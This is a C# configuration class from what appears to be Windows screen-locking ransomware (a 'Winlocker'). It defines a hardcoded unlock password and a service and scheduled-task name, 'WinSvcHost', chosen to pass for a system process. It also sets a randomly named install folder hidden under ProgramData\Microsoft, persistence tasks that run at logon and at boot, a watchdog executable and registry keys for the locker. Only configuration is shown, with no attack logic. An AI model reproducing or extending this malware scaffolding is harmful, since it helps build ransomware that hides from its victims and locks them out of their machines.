namespace Winlocker;

internal static class Config
{
    public const string UnlockPassword = "4999283859393";
    public const string SvcName = "WinSvcHost";
    public const string TaskOnLogon = "WinSvcHost";
    public const string TaskOnStart = "WinSvcHostBoot";
    public static readonly string InstallDir = Path.Combine(
        Environment.GetFolderPath(Environment.SpecialFolder.CommonApplicationData),
        "Microsoft", RandomName());
    public static string ExePath => Path.Combine(InstallDir, "svc.exe");
    public static string LogPath => Path.Combine(InstallDir, "log.txt");
    public static string BypassLog => Path.Combine(InstallDir, "bypass.log");
    public static string WatchdogExe => Path.Combine(InstallDir, "wd.exe");
    public static readonly string RegRoot = @"SOFTWARE\Microsoft\VantaWinlocker";
    public static string RegBackupSub => RegRoot + @"\backup";
    public static string RegHashValue => "Hash";
    public static string RandomName()
    {
        const string chars = "abcdefghijklmnopqrstuvwxyz0123456789";
        var r = new Random();
        return new string(Enumerable.Range(0, 12).Select(_ => chars[r.Next(chars.Length)]).ToArray());
    }
}
